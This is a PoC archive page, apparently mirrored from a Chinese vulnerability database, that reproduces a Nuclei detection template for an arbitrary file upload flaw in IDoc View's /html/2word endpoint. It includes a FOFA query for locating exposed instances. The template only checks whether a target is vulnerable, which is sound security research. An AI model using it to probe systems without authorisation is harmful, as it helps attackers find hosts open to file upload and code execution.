---
title: 'idocview-2word-fileupload: IDoc View /html/2word - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: idocview-2word-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-2word-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/t1U-uwCY46-IoUnY6MyZoHDoXS477fJ-ZfUHxQA_qVSBCeuwAL3e-BJ0FzZV9bGQOWwpzh_vv45h4e4caAp4t0-C6LAkPtJr_oTQYvjv0tBphTluaxI8KA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-2word-fileupload.yaml
- https://s4e.io/tools/idoc-view-arbitrary-file-upload
---

# idocview-2word-fileupload: IDoc View /html/2word - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t1U-uwCY46-IoUnY6MyZoHDoXS477fJ-ZfUHxQA_qVSBCeuwAL3e-BJ0FzZV9bGQOWwpzh_vv45h4e4caAp4t0-C6LAkPtJr_oTQYvjv0tBphTluaxI8KA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：idocview-2word-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: idocview-2word-fileupload

info:
  name: IDoc View /html/2word - Arbitrary File Upload
  author: DhiyaneshDK
  severity: high
  metadata:
    verified: true
    max-request: 1
    fofa-query: title=="在线文档预览 - I Doc View"
  tags: idoc,rce,instrusive,file-upload,vuln

variables:
  file: "{{to_lower(rand_text_alpha(5))}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/html/2word?url={{file}}"

    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - "{{md5(file)}}.docx"

      - type: status
        status:
          - 200
# digest: 490a004630440220724762540cb2c1bcd96d108d2ef238c904bccf7e82b48d80882d8eb54fafd5ee02202fdf8ded3558c7d41c3866e0f92ecad2a6a3656d0a0bdb04c784ed91f5e15df0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_idocview-2word-fileupload-idoc-view-html-2word-arbitrary-file-upload.yaml`](../../pocs/2025/2025_idocview-2word-fileupload-idoc-view-html-2word-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-2word-fileupload.yaml
- https://s4e.io/tools/idoc-view-arbitrary-file-upload
